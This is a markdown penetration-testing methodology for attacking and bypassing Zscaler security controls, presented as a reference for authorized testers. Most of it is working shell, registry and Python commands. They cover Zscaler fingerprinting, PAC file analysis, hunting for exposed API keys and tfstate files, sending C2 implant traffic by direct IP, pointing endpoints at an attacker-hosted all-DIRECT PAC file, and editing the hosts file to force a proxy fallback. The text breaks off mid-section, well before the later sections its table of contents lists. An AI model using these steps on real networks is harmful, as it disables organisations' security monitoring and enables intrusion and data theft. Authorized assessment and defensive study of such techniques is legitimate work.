# Zscaler Penetration Testing & Bypass Methodology

> **Classification:** Authorized Penetration Testing Reference  
> **Author:** Hex 🔮 | Built for offensive security professionals  
> **Last Updated:** 2026-03-30  
> **Scope:** ZIA, ZPA, Client Connector, ZDX, Admin Portal, Cloud Configuration  

**Prerequisites:** Written authorization for Zscaler assessment. A purchased/controlled domain for categorization abuse and C2 relay. Understanding of the target's Zscaler tier and deployment model.

---

## Table of Contents

1. [Zscaler Architecture Overview](#1-zscaler-architecture-overview)
2. [Reconnaissance & Enumeration](#2-reconnaissance--enumeration)
3. [ZIA Bypass Techniques](#3-zia-internet-access-bypass-techniques)
4. [ZPA Attacks](#4-zpa-private-access-attacks)
5. [Authentication & Admin Portal Attacks](#5-authentication--admin-portal-attacks)
6. [Cloud Configuration Exploitation](#6-cloud-configuration-exploitation)
7. [C2 and Data Exfiltration Through Zscaler](#7-c2-and-data-exfiltration-through-zscaler)
8. [Client-Side Attacks](#8-client-side-attacks)
9. [Evasion & Anti-Detection](#9-evasion--anti-detection)
10. [Post-Exploitation in Zscaler-Protected Environments](#10-post-exploitation-in-zscaler-protected-environments)
11. [Tool Reference](#11-tool-reference)
12. [Checklists](#12-checklists)

---

## 1. Zscaler Architecture Overview

Understanding the architecture is critical before attacking it. Zscaler is a cloud-native security stack — there's no single appliance to bypass. You're fighting a distributed cloud proxy with enforcement nodes worldwide.

### 1.1 ZIA (Zscaler Internet Access)

ZIA is a cloud proxy/SWG (Secure Web Gateway) that inspects and controls outbound internet traffic.

**Traffic Flow:**
```
Endpoint → Client Connector (tunnel) → Zscaler Enforcement Node (ZEN) → Internet
                    OR
Endpoint → PAC file → Proxy (port 80/443) → ZEN → Internet
                    OR
Branch Office → GRE/IPSec Tunnel → ZEN → Internet
```

**Key Components:**
- **Zscaler Enforcement Nodes (ZENs):** Cloud proxy nodes deployed in 150+ data centers globally. Traffic is routed to the nearest ZEN based on source IP geolocation or Client Connector configuration.
- **PAC Files:** JavaScript files that determine which traffic goes through Zscaler vs. direct. Hosted at URLs like `pac.zscaler.net/<company>/proxy.pac` or `gateway.<cloud>.net/pac`.
- **SSL Inspection:** ZIA performs MITM on TLS traffic using a Zscaler-issued subordinate CA certificate installed on endpoints. The Zscaler root CA (`Zscaler Intermediate Root CA`) must be in the endpoint's trust store.
- **GRE/IPSec Tunnels:** Branch offices forward traffic to ZENs via GRE or IPSec tunnels. Source IP of the tunnel is used for tenant identification.
- **Cloud Firewall:** L3/L4 firewall rules applied at the ZEN before proxy processing.
- **Sandbox:** Cloud-based sandbox (Zscaler Cloud Sandbox) for detonating suspicious files.
- **DLP Engine:** Inline DLP inspection for outbound data.

**Enforcement Model:**
```
Client → DNS Resolution → PAC/Tunnel → ZEN (Authentication) → 
  SSL Inspection → URL Filtering → Cloud Firewall → 
  Threat Protection → DLP → Sandbox → Internet
```

**What ZIA Inspects:**
- HTTP/HTTPS traffic (ports 80, 443 by default, configurable)
- FTP over HTTP
- DNS (if DNS Control is enabled)
- Non-standard ports (if configured)

**What ZIA Typically Does NOT Inspect:**
- Non-HTTP protocols on non-configured ports
- Raw TCP/UDP (unless Cloud Firewall is configured for it)
- ICMP (passes through or is blocked, not deeply inspected)
- DNS (unless DNS Control or DNS Gateway is enabled — many orgs skip this)

### 1.2 ZPA (Zscaler Private Access)

ZPA replaces traditional VPNs with zero-trust application access. It uses an inside-out connection model — App Connectors in the private network initiate outbound connections to the Zscaler broker.

**Architecture:**
```
User (Client Connector) → Zscaler Broker → App Connector → Private Application
                                ↑                    ↑
                          Cloud-hosted          On-prem/IaaS
                          (no inbound)          (outbound only)
```

**Key Components:**
- **App Connectors:** Lightweight VMs/containers deployed in the private network. They establish persistent outbound TLS tunnels to Zscaler's cloud broker. They NEVER accept inbound connections.
- **Service Edges (formerly Private Service Edges):** On-prem instances of the ZPA broker for latency-sensitive deployments.
- **Broker:** Cloud component that brokers connections between users and App Connectors. The user never gets direct network access to the private network.
- **Application Segments:** Defined applications (IP:port or FQDN:port combinations) that users can access through ZPA.
- **Access Policies:** Rules determining who can access which application segments based on user identity, device posture, location, etc.
- **Posture Profiles:** Device compliance checks (OS version, disk encryption, AV status, domain-joined, etc.).

**ZPA Security Model (from attacker's perspective):**
- No direct network path from user to private app — the broker mediates everything
- App Connectors authenticate to the broker with provisioning keys + certificates
- Micro-segmentation: users can only access defined application segments, not full network ranges (in theory — misconfigurations happen)
- Session-based access: no persistent tunnels from user to internal network

**Attack Implications:**
- Compromising an App Connector gives you the network position of that connector (usually internal network)
- If application segments are defined broadly (e.g., `10.0.0.0/8:*`), compromising ZPA access = full network access
- App Connector provisioning keys are high-value targets
- Service Edges are on-prem and potentially attackable from inside the network

### 1.3 Client Connector (Z-App / Zscaler App)

The endpoint agent that enforces Zscaler on user devices. Available for Windows, macOS, Linux, iOS, Android.

**What It Does:**
- Establishes a tunnel (Z-Tunnel 1.0 or Z-Tunnel 2.0) to the nearest ZEN
- Enforces ZIA and ZPA policies
- Performs device posture checks for ZPA access policies
- Reports device telemetry to ZDX
- Handles authentication (SAML, client certificates, machine certificates)

**Tunnel Modes:**
- **Z-Tunnel 1.0:** Tunnels only HTTP/HTTPS (ports 80/443) + DNS to ZEN. Other traffic goes direct.
- **Z-Tunnel 2.0:** Tunnels ALL traffic to ZEN (like a full tunnel VPN). More comprehensive but more impactful on performance.
- **Packet Filter Based (PFB):** Uses OS-level packet filtering for tunnel enforcement (harder to bypass than app-level).
- **Tunnel with Local Proxy (TLP):** Uses a local proxy for HTTP/S interception.

**Key Files (Windows):**
```
C:\Program Files\Zscaler\ZSATunnel\        # Tunnel service
C:\Program Files\Zscaler\ZSAService\       # Main service  
C:\Program Files\Zscaler\ZSATray\          # UI tray app
C:\ProgramData\Zscaler\                    # Configuration, logs, certs
C:\ProgramData\Zscaler\ZSATunnel\config.json  # Tunnel configuration
C:\ProgramData\Zscaler\logs\               # Log files
```

**Key Files (macOS):**
```
/Applications/Zscaler/                     # Application
/Library/Application Support/Zscaler/      # Config and logs
/var/log/zscaler/                          # Logs
```

**Key Files (Linux):**
```
/opt/zscaler/                              # Installation
/opt/zscaler/bin/                          # Binaries
/etc/zscaler/                             # Configuration
/var/log/zscaler/                          # Logs
```

**Services (Windows):**
```
ZSATunnelService    # Tunnel service — the core enforcement
ZSAService          # Main agent service
ZSAUpdater          # Update service
```

**Tamper Protection:**
- Services run as SYSTEM
- Uninstall requires admin password (configurable)
- Registry keys protected (varies by configuration)
- Process protection (anti-kill) — varies by version
- Some deployments use strict tamper protection requiring a one-time password from admin portal

### 1.4 ZDX (Zscaler Digital Experience)

ZDX monitors user experience metrics. From a recon perspective:

- **Endpoint telemetry:** Device info, OS version, installed software, network configuration
- **Web probes:** Synthetic monitoring to configured targets — reveals which apps the org uses
- **CloudPath:** Traceroute-like path analysis — reveals network topology
- **Score metrics:** Exposes network performance data that can reveal infrastructure details

**ZDX Recon Value:**
- CloudPath data reveals ISP, internal routing, and cloud provider paths
- Web probe targets reveal critical business applications
- Device inventory data is useful for planning client-side attacks

### 1.5 Cloud Infrastructure

**Zscaler Cloud Instances:**
| Cloud | Domain | Region |
|-------|--------|--------|
| zscaler.net | *.zscaler.net | Primary US |
| zscalerone.net | *.zscalerone.net | US |
| zscalertwo.net | *.zscalertwo.net | US |
| zscloud.net | *.zscloud.net | EU (GDPR) |
| zscalerthree.net | *.zscalerthree.net | US Gov |
| zscalerbeta.net | *.zscalerbeta.net | Beta |
| zscalergov.net | *.zscalergov.net | US Gov (FedRAMP) |
| zspreview.net | *.zspreview.net | Preview |

**Key Endpoints:**
```
admin.zscaler.net              # Admin portal (varies by cloud)
admin.zscloud.net              # EU admin portal
login.<cloud>.net              # Authentication endpoint
pac.<cloud>.net                # PAC file hosting
gateway.<cloud>.net            # ZEN gateway / PAC endpoint  
mobile.<cloud>.net             # Mobile device enrollment
api.<cloud>.net                # API endpoint (rarely exposed)
connector.<cloud>.net          # App Connector communication
broker.<cloud>.net             # ZPA broker
enrollment.<cloud>.net         # Client Connector enrollment
d32a6ru7mhaq0c.cloudfront.net # CDN (update distribution, varies)
```

### 1.6 Key Components to Target

| Component | Attack Surface | Priority |
|-----------|---------------|----------|
| Admin Portal | Auth bypass, privesc, API abuse | HIGH |
| PAC File Endpoint | Logic analysis, manipulation | HIGH |
| Client Connector | Local privesc, disable/bypass, cred theft | HIGH |
| App Connectors | Provisioning key theft, compromise for lateral movement | HIGH |
| SSL Inspection Cert | Extraction, trust manipulation | MEDIUM |
| SCIM Provisioning | User/group manipulation | MEDIUM |
| IdP Integration | SAML attacks, auth bypass | HIGH |
| ZPA Broker | Session hijack, policy bypass | MEDIUM |
| GRE/IPSec Tunnels | Tunnel injection, source IP spoof | LOW |
| Zscaler API | Key exposure, unauthorized access | MEDIUM |

---

## 2. Reconnaissance & Enumeration

### 2.1 Identifying Zscaler in the Environment

**Via DNS:**
```bash
# Check if DNS is resolving through Zscaler
nslookup -type=A gateway.zscaler.net
nslookup -type=A gateway.zscloud.net

# Check if client's DNS resolves to Zscaler IPs
dig +short any-external-site.com
# If resolving to Zscaler ZEN IPs (look for 165.225.x.x, 104.129.x.x, 136.226.x.x ranges)

# Reverse lookup of Zscaler ranges
for ip in 165.225.{0..255}.1; do
  host $ip 2>/dev/null | grep -v "not found" &
done
wait

# Check PAC file DNS entries
dig +short pac.zscaler.net
dig +short pac.zscloud.net
dig +short pac.zscalerone.net
dig +short pac.zscalertwo.net
```

**Via HTTP Headers:**
```bash
# Zscaler adds specific headers to proxied traffic
curl -sI https://example.com | grep -i "zscaler\|x-zscaler\|via.*zscaler"

# Check for Zscaler's X-Zscaler-RequestID header
curl -sI https://example.com | grep -i "x-zscaler"

# Expected output when behind Zscaler:
# Via: 1.1 zscaler.net (Zscaler/6.1)
# X-Zscaler-RequestID: <uuid>
```

**Via Certificates:**
```bash
# Check the issuing CA on HTTPS connections
echo | openssl s_client -connect example.com:443 2>/dev/null | openssl x509 -noout -issuer
# If behind SSL inspection, issuer will contain "Zscaler" or org's subordinate CA

# Get the full certificate chain
echo | openssl s_client -showcerts -connect example.com:443 2>/dev/null | \
  openssl x509 -noout -text | grep -A2 "Issuer:"

# Expected output when SSL inspection is active:
# Issuer: C = US, ST = California, L = San Jose, O = Zscaler Inc., 
#         OU = Zscaler Inc., CN = Zscaler Intermediate Root CA (zscaler.net)
```

**Via PAC File Detection:**
```bash
# Check browser proxy settings (Windows)
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" /v AutoConfigURL

# Check system proxy (macOS)  
scutil --proxy | grep -i "URL\|Proxy"
networksetup -getautoproxyurl "Wi-Fi"

# Check for PAC file URL in environment
env | grep -i proxy
echo $http_proxy $https_proxy $HTTP_PROXY $HTTPS_PROXY

# Linux - check various proxy configs
cat /etc/environment | grep -i proxy
gsettings get org.gnome.system.proxy autoconfig-url 2>/dev/null
```

**Via Client Connector Detection:**
```bash
# Windows - check for Zscaler processes
tasklist | findstr -i "zscaler\|ZSA\|ZSTunnel"
# Look for: ZSATunnelService.exe, ZSAService.exe, ZSATray.exe

# Windows - check services
sc query ZSATunnelService
sc query ZSAService

# macOS
ps aux | grep -i zscaler
launchctl list | grep -i zscaler

# Linux
ps aux | grep -i zscaler
systemctl list-units | grep -i zscaler
ls /opt/zscaler/bin/
```

**Via Network Fingerprinting:**
```bash
# Check what your traffic's external IP resolves to
curl -s ifconfig.me
curl -s ipinfo.io
# Zscaler ZEN IPs are in well-known ranges — check ASN

# Check ASN
curl -s "https://ipinfo.io/$(curl -s ifconfig.me)" | jq .org
# Expected: "AS62044 Zscaler, Inc." or "AS22616 Zscaler, Inc."

# Traceroute to identify Zscaler hops
traceroute -T -p 443 example.com
mtr --report example.com
```

### 2.2 Fingerprinting Zscaler Deployment Type

```bash
# Determine enforcement method
# Method 1: Check for Client Connector tunnel
# Windows
netstat -an | findstr "443" | findstr "ESTABLISHED"
# Look for connections to Zscaler IP ranges

# Method 2: Check for PAC-based enforcement
# If AutoConfigURL is set but no Client Connector → PAC-only deployment
# This is significantly easier to bypass

# Method 3: Check for GRE/IPSec tunnel (branch office)
# If source IP hitting Zscaler is the branch firewall → tunnel-based
ip route show
# Look for GRE tunnel interfaces

# Determine tunnel mode
# Windows - check Client Connector config
type "C:\ProgramData\Zscaler\ZSATunnel\config.json" 2>nul
# Look for "tunnelMode": "z-tunnel2" vs "z-tunnel1"

# Check if Z-Tunnel 2.0 (full tunnel) is active
# If ALL traffic goes through Zscaler (not just HTTP/S), it's Z-Tunnel 2.0
# Test with a raw TCP connection to a non-HTTP port
nc -v your-server.com 8443
# If this times out but HTTP works → Z-Tunnel 1.0 (HTTP only)
# If this works through Zscaler → Z-Tunnel 2.0

# Check what's being tunneled
# Windows - check route table for Zscaler routes
route print | findstr "165.225\|104.129\|136.226"

# macOS
netstat -rn | grep -i "utun\|ipsec"
ifconfig | grep -A5 "utun"
```

### 2.3 Enumerating Zscaler Cloud Instance

The target's Zscaler cloud instance determines which domain cluster they use.

```bash
# Method 1: From PAC file URL
curl -s "http://pac.zscaler.net/<company>/proxy.pac" 2>/dev/null
curl -s "http://pac.zscloud.net/<company>/proxy.pac" 2>/dev/null

# Method 2: From Client Connector config
# Windows
findstr /s /i "cloud" "C:\ProgramData\Zscaler\*"
type "C:\ProgramData\Zscaler\ZSATunnel\config.json" | findstr -i "cloud\|zscaler"

# Method 3: From SSL inspection certificate
echo | openssl s_client -connect example.com:443 2>/dev/null | \
  openssl x509 -noout -issuer | grep -oP '(zscaler\.net|zscloud\.net|zscalerone\.net|zscalertwo\.net)'

# Method 4: From DNS resolution of Zscaler hostnames
for cloud in zscaler.net zscloud.net zscalerone.net zscalertwo.net zscalerthree.net; do
  echo "=== $cloud ==="
  dig +short gateway.$cloud
done

# Method 5: From HTTP response headers
curl -sI https://example.com 2>/dev/null | grep -i "via.*zscaler"
# The Via header often reveals the cloud: "Via: 1.1 zscaler.net"
```

### 2.4 PAC File Retrieval and Analysis

PAC files are JavaScript that determine routing decisions. They're goldmines for bypass conditions.

```bash
# Common PAC file URLs — try all permutations
CLOUDS="zscaler.net zscloud.net zscalerone.net zscalertwo.net"
for cloud in $CLOUDS; do
  echo "=== Testing $cloud ==="
  # Standard PAC URL formats
  curl -sL "http://pac.$cloud/proxy.pac" -o "pac_${cloud}.js" 2>/dev/null
  curl -sL "http://gateway.$cloud/pac" -o "pac_gw_${cloud}.js" 2>/dev/null
  # Company-specific PAC URLs (need company name)
  # curl -sL "http://pac.$cloud/<companyname>/proxy.pac"
done

# If you know the company name
COMPANY="targetcorp"
curl -sL "http://pac.zscaler.net/$COMPANY/proxy.pac" -o pac_target.js

# Retrieve PAC from system settings
# Windows PowerShell
# [System.Net.WebRequest]::GetSystemWebProxy().GetProxy("http://example.com")

# Analyze PAC file for bypass conditions
cat pac_target.js | grep -i "DIRECT\|bypass\|exception\|dnsDomainIs\|isInNet\|shExpMatch"
```

**PAC File Analysis Methodology:**

```javascript
// Key functions to look for in PAC files:
// 1. dnsDomainIs(host, "domain.com") — domain-based bypass
// 2. isInNet(host, "10.0.0.0", "255.0.0.0") — IP range bypass
// 3. shExpMatch(host, "*.internal.com") — wildcard bypass
// 4. isPlainHostName(host) — single-label hostname bypass
// 5. localHostOrDomainIs(host, "server.domain.com") — specific host bypass
// 6. myIpAddress() — source IP based routing

// Example bypass conditions commonly found:
function FindProxyForURL(url, host) {
    // BYPASS: Plain hostnames go direct (single-label names)
    if (isPlainHostName(host)) return "DIRECT";
    
    // BYPASS: Internal IP ranges
    if (isInNet(host, "10.0.0.0", "255.0.0.0")) return "DIRECT";
    if (isInNet(host, "172.16.0.0", "255.240.0.0")) return "DIRECT";
    if (isInNet(host, "192.168.0.0", "255.255.0.0")) return "DIRECT";
    
    // BYPASS: Specific domains (VPN, conferencing, etc.)
    if (dnsDomainIs(host, ".zoom.us")) return "DIRECT";
    if (dnsDomainIs(host, ".teams.microsoft.com")) return "DIRECT";
    if (dnsDomainIs(host, ".webex.com")) return "DIRECT";
    
    // BYPASS: Certificate-pinned applications
    if (dnsDomainIs(host, ".apple.com")) return "DIRECT";
    
    // Everything else through Zscaler
    return "PROXY gateway.zscaler.net:80; PROXY gateway.zscaler.net:443";
}
```

```bash
# Extract all DIRECT bypass domains from PAC file
grep -oP 'dnsDomainIs\(host,\s*"([^"]+)"\)' pac_target.js | \
  grep -oP '"[^"]+"' | tr -d '"' | sort -u > bypass_domains.txt

# Extract all DIRECT bypass IP ranges
grep -oP 'isInNet\([^)]+\)' pac_target.js | sort -u > bypass_ranges.txt

# Extract all shExpMatch patterns
grep -oP 'shExpMatch\([^)]+\)' pac_target.js | sort -u > bypass_patterns.txt

# Full PAC file analysis script
python3 -c "
import re, sys
with open('pac_target.js') as f:
    content = f.read()

print('=== DIRECT Bypass Conditions ===')
# Find all conditions leading to DIRECT
blocks = re.findall(r'if\s*\(([^)]+)\)\s*return\s*\"DIRECT\"', content)
for b in blocks:
    print(f'  {b}')

print('\n=== Proxy Endpoints ===')
proxies = re.findall(r'PROXY\s+([^;\"]+)', content)
for p in set(proxies):
    print(f'  {p.strip()}')

print('\n=== Domains Bypassed ===')
domains = re.findall(r'dnsDomainIs\(host,\s*\"([^\"]+)\"\)', content)
for d in sorted(set(domains)):
    print(f'  {d}')

print('\n=== IP Ranges Bypassed ===')
ranges = re.findall(r'isInNet\((?:host|dnsResolve\(host\)),\s*\"([^\"]+)\",\s*\"([^\"]+)\"\)', content)
for ip, mask in ranges:
    print(f'  {ip}/{mask}')
"
```

### 2.5 SSL Inspection Certificate Analysis

```bash
# Identify the Zscaler SSL inspection certificate
echo | openssl s_client -connect www.google.com:443 2>/dev/null | \
  openssl x509 -noout -text | head -30

# Check full certificate chain
echo | openssl s_client -showcerts -connect www.google.com:443 2>/dev/null

# Extract the Zscaler intermediate CA certificate
echo | openssl s_client -showcerts -connect www.google.com:443 2>/dev/null | \
  awk '/BEGIN CERTIFICATE/,/END CERTIFICATE/{ if(/BEGIN/) n++; if(n==2) print }' > zscaler_ca.pem

# Analyze the Zscaler CA
openssl x509 -in zscaler_ca.pem -noout -text

# Key things to note:
# - Issuer CN (e.g., "Zscaler Intermediate Root CA (zscaler.net)")
# - Validity period
# - Key usage (should have Certificate Sign)
# - Whether it's a subordinate of the org's CA or Zscaler's root

# Check if SSL inspection is active for specific sites
for site in google.com github.com slack.com dropbox.com; do
  issuer=$(echo | openssl s_client -connect $site:443 2>/dev/null | \
    openssl x509 -noout -issuer 2>/dev/null)
  echo "$site: $issuer"
done
# Sites showing Zscaler issuer = inspected
# Sites showing original issuer = bypassed (not inspected)

# Find which certificate pinning sites bypass inspection
PINNED_SITES="
apple.com
icloud.com  
appsto.re
mzstatic.com
microsoft.com
windowsupdate.com
dropbox.com
api.twitter.com
"
for site in $PINNED_SITES; do
  issuer=$(echo | openssl s_client -connect $site:443 2>/dev/null | \
    openssl x509 -noout -issuer 2>/dev/null)
  if ! echo "$issuer" | grep -qi "zscaler"; then
    echo "[BYPASS] $site — NOT inspected (original cert): $issuer"
  else
    echo "[INSPECTED] $site: $issuer"
  fi
done

# On Windows, find the Zscaler CA in the certificate store
# PowerShell:
# Get-ChildItem Cert:\LocalMachine\Root | Where-Object {$_.Issuer -match "Zscaler"}
# Get-ChildItem Cert:\LocalMachine\CA | Where-Object {$_.Issuer -match "Zscaler"}
```

### 2.6 Identifying ZPA-Protected Applications

```bash
# ZPA applications don't resolve to public IPs — they resolve to internal IPs
# via the Client Connector's local DNS override

# If Client Connector is installed, check DNS overrides
# Windows
ipconfig /displaydns | findstr -i "100.64\|synthetic\|zpa"

# ZPA uses CGNAT range (100.64.0.0/10) for synthetic IPs
# Connections to 100.64.x.x are ZPA-brokered

# Check routing table for ZPA routes
# Windows
route print | findstr "100.64"
# macOS/Linux
netstat -rn | grep "100.64"

# Enumerate ZPA apps by trying known internal hostnames
# These will resolve to 100.64.x.x IPs if accessible via ZPA
for host in $(cat internal_hostnames.txt); do
  ip=$(dig +short $host 2>/dev/null)
  if echo "$ip" | grep -q "100.64"; then
    echo "[ZPA] $host → $ip"
  fi
done

# Check Client Connector logs for ZPA application information
# Windows
findstr /s /i "application\|segment\|connector" "C:\ProgramData\Zscaler\logs\*"
# macOS
grep -ri "application\|segment\|connector" /Library/Application\ Support/Zscaler/logs/
```

### 2.7 Admin Portal Enumeration

```bash
# Identify which admin portal the target uses
for portal in admin.zscaler.net admin.zscloud.net admin.zscalerone.net \
  admin.zscalertwo.net admin.zscalerthree.net; do
  echo "=== $portal ==="
  curl -sI "https://$portal" | head -5
  echo
done

# Check for exposed admin portal login pages
curl -sL "https://admin.zscaler.net" | grep -i "login\|sign in\|company"

# Attempt company name enumeration on login page
# Some portals reveal tenant existence via login flow
curl -s "https://admin.zscaler.net/signin" \
  -H "Content-Type: application/json" \
  -d '{"username":"test@targetcorp.com"}' 2>/dev/null

# Check for Zscaler API endpoints
for api in api.zscaler.net api.zscloud.net; do
  curl -sI "https://$api/api/v1/" | head -5
done

# Zscaler API documentation endpoints (may be accessible)
curl -s "https://help.zscaler.com/zia/api" | head -50
```

### 2.8 Client Connector Version Enumeration

```bash
# Windows — get installed version
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v version 2>nul
wmic product where "name like '%Zscaler%'" get name,version

# Check running process version
wmic process where "name like '%ZSA%'" get ExecutablePath
# Then check file version:
# PowerShell: (Get-Item "C:\Program Files\Zscaler\ZSATunnel\ZSATunnelService.exe").VersionInfo

# macOS
defaults read /Applications/Zscaler/Zscaler.app/Contents/Info.plist CFBundleVersion
mdls -name kMDItemVersion /Applications/Zscaler/Zscaler.app

# Linux
/opt/zscaler/bin/zstunnel --version 2>/dev/null
dpkg -l | grep -i zscaler
rpm -qa | grep -i zscaler

# Check for outdated/vulnerable versions
# Compare against known CVEs (see Section 8)
```

### 2.9 SAML/IdP Integration Enumeration

```bash
# Identify IdP from Zscaler login flow
# Navigate to the Zscaler Client Connector login or admin portal
# Observe SAML redirect — reveals IdP (Okta, Azure AD, Ping, etc.)

# Check for SAML metadata endpoints
curl -sL "https://admin.zscaler.net/saml/metadata" 2>/dev/null | head -20

# If using Okta
# Look for *.okta.com or *.oktapreview.com redirects during auth

# If using Azure AD
# Look for login.microsoftonline.com redirects
# Enumerate Azure AD tenant:
curl -s "https://login.microsoftonline.com/targetcorp.com/.well-known/openid-configuration" | jq .

# Check for SCIM provisioning endpoints
# SCIM is used to sync users/groups from IdP to Zscaler
# If SCIM endpoint is exposed with weak auth, you can manipulate user/group membership

# From compromised endpoint, check for SAML tokens
# Windows
dir /s /b "C:\Users\*\AppData\*" 2>nul | findstr -i "saml\|token\|zscaler"
```

### 2.10 Zscaler API Endpoint Discovery

```bash
# ZIA API base URLs by cloud
ZIA_API_BASES="
zsapi.zscaler.net
zsapi.zscloud.net
zsapi.zscalerone.net
zsapi.zscalertwo.net
zsapi.zscalerthree.net
"

# ZPA API base URL
ZPA_API="https://config.private.zscaler.com/mgmtconfig/v1/admin"

# Test API accessibility
for base in $ZIA_API_BASES; do
  code=$(curl -so /dev/null -w "%{http_code}" "https://$base/api/v1/status" 2>/dev/null)
  echo "https://$base → HTTP $code"
done

# ZIA API authentication test
# If you have API credentials:
curl -s "https://zsapi.zscaler.net/api/v1/authenticatedSession" \
  -H "Content-Type: application/json" \
  -d '{
    "apiKey": "REDACTED",
    "username": "admin@targetcorp.com",
    "password": "REDACTED",
    "timestamp": "'$(date +%s000)'"
  }'

# Note: ZIA API key is obfuscated with a timestamp-based algorithm
# The obfuscation is: key XOR'd with timestamp seed
# If you find the API key, you still need the obfuscation algorithm

# Search for exposed API keys in common locations
# GitHub dorking
# "zsapi" OR "zscaler" "apiKey" site:github.com
# "ZSCALER_API_KEY" site:github.com
# "zscaler" "client_secret" site:github.com

# Check Terraform state files
find / -name "*.tfstate" -exec grep -l "zscaler" {} \; 2>/dev/null
find / -name "*.tf" -exec grep -l "zscaler" {} \; 2>/dev/null
```

### 2.11 DNS Resolution Patterns

```bash
# Zscaler uses specific DNS patterns for traffic steering

# Check if DNS queries go through Zscaler
dig @8.8.8.8 example.com +short    # Direct DNS
dig example.com +short              # System DNS (may go through Zscaler)
# Compare results — if different, Zscaler may be manipulating DNS

# Check for Zscaler DNS Control
# If enabled, DNS queries are redirected to Zscaler's DNS proxy
nslookup example.com
# Server line will show if using Zscaler DNS (127.0.0.1 or Zscaler IP)

# ZPA DNS behavior
# When accessing ZPA apps, the Client Connector intercepts DNS
# and returns synthetic IPs in the 100.64.0.0/10 range
nslookup internal-app.targetcorp.com
# If it returns 100.64.x.x → ZPA is handling this app

# Test DNS resolution with and without Client Connector
# Disable CC (if possible) and compare DNS results

# Check DNS cache for Zscaler-related entries
# Windows
ipconfig /displaydns | findstr -i "zscaler\|pac\|gateway\|100.64"
```

---

## 3. ZIA (Internet Access) Bypass Techniques

### 3a. PAC File Bypass

#### 3a.1 PAC File Analysis — Extracting Bypass Conditions

**Description:** PAC files contain JavaScript logic that determines which traffic goes through Zscaler and which goes direct. Analyzing these reveals legitimate bypass paths.

**Prerequisites:** Access to the PAC file (usually retrievable without authentication).

**Steps:**
```bash
# 1. Retrieve the PAC file
curl -s "http://pac.zscaler.net/targetcorp/proxy.pac" > target_pac.js

# 2. Format and analyze
# Use a JavaScript beautifier for readability
js-beautify target_pac.js > target_pac_pretty.js 2>/dev/null || \
  python3 -c "
import re
with open('target_pac.js') as f:
    content = f.read()
# Basic formatting
content = re.sub(r';', ';\n', content)
content = re.sub(r'\{', '{\n', content)
content = re.sub(r'\}', '\n}\n', content)
print(content)
" > target_pac_pretty.js

# 3. Extract all bypass conditions
echo "=== Domains with DIRECT access ==="
grep -oP '(?:dnsDomainIs|shExpMatch)\([^,]+,\s*"([^"]+)"' target_pac_pretty.js

echo "=== IP ranges with DIRECT access ==="
grep -oP 'isInNet\([^,]+,\s*"([^"]+)",\s*"([^"]+)"' target_pac_pretty.js

echo "=== Other bypass conditions ==="
grep -B2 "DIRECT" target_pac_pretty.js | grep -v "^--$"
```

**Verification:** Access a resource matching a bypass condition and confirm traffic goes direct (check with `curl -v` — no Zscaler headers).

**Detection Risk:** LOW — PAC file retrieval is normal client behavior.

#### 3a.2 Direct IP Access Bypass

**Description:** If Zscaler routing relies on DNS domain matching (via PAC file), accessing resources by IP address may bypass the proxy entirely.

**Prerequisites:** PAC-based deployment (not Client Connector with Z-Tunnel 2.0).

**Steps:**
```bash
# 1. Resolve your target to an IP
TARGET_IP=$(dig +short your-c2-server.com)

# 2. Access via IP directly
curl -v "https://$TARGET_IP/" -H "Host: your-c2-server.com" -k

# 3. If the PAC file only matches on domain names (dnsDomainIs, shExpMatch),
#    IP-based access may route DIRECT

# 4. For C2, configure your implant to connect to IP directly
#    instead of resolving the domain through the proxy

# 5. Test if IP access bypasses:
# With proxy (should show Zscaler headers):
curl -x "http://gateway.zscaler.net:80" "https://example.com" -sI 2>/dev/null | grep -i zscaler
# Without proxy (direct IP):
curl "https://93.184.216.34/" -H "Host: example.com" -k -sI 2>/dev/null | grep -i zscaler
```

**Verification:** No Zscaler headers in response, different source IP visible on your server.

**Detection Risk:** LOW-MEDIUM — Direct IP access is unusual but not alarming. Depends on whether Cloud Firewall inspects non-proxied traffic.

#### 3a.3 PAC File Manipulation on Endpoints

**Description:** If you have local admin access, you can modify or replace the PAC file configuration to route traffic direct.

**Prerequisites:** Local admin access on endpoint.

**Steps:**
```bash
# Windows — change proxy settings via registry
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" \
  /v AutoConfigURL /t REG_SZ /d "" /f

# Or point to your own PAC file that returns DIRECT for everything
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" \
  /v AutoConfigURL /t REG_SZ /d "http://your-server.com/bypass.pac" /f

# Your bypass PAC file (host on your server):
cat > bypass.pac << 'EOF'
function FindProxyForURL(url, host) {
    return "DIRECT";
}
EOF

# Windows — disable proxy entirely
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" \
  /v ProxyEnable /t REG_DWORD /d 0 /f

# macOS — disable auto proxy
networksetup -setautoproxystate "Wi-Fi" off
networksetup -setwebproxystate "Wi-Fi" off
networksetup -setsecurewebproxystate "Wi-Fi" off

# Linux — unset proxy environment variables
unset http_proxy https_proxy HTTP_PROXY HTTPS_PROXY
# Also check /etc/environment, /etc/profile.d/, ~/.bashrc
```

**Verification:** `curl -s ifconfig.me` should return your real IP, not a Zscaler ZEN IP.

**Detection Risk:** HIGH — If Client Connector is installed, it will detect and re-enforce proxy settings. If only PAC-based deployment, this may go unnoticed until compliance scan. Zscaler logs will show the user's traffic stopping.

#### 3a.4 Forcing PAC File Download Failure

**Description:** If the PAC file URL is unreachable, browsers typically fall back to DIRECT access. You can block the PAC URL to trigger this.

**Prerequisites:** Ability to modify DNS or hosts file.

**Steps:**
```bash
# 1. Block PAC file URL via hosts file
# Windows (run as admin):
echo 127.0.0.1 pac.zscaler.net >> C:\Windows\System32\drivers\etc\hosts
echo 127.0.0.1 pac.zscloud.net >> C:\Windows\System32\drivers\etc\hosts
echo 127.0.0.1 gateway.zscaler.net >> C:\Windows\System32\drivers\etc\hosts

# macOS/Linux:
echo "127.0.0.1 pac.zscaler.net" | sudo tee -a /etc/hosts
echo "127.0.0.1 pac.zscloud.net" | sudo tee -a /etc/hosts

# 2. Flush DNS cache
# Windows: ipconfig /flushdns
# macOS: sudo dscacheutil -flushcache && sudo killall -HUP mDNSResponder
# Linux: sudo systemd-resolve --flush-caches

# 3. Restart browser — it will fail to download PAC, fall back to DIRECT

# 4. Alternatively, block at the firewall level
# Windows (PowerShell as admin):
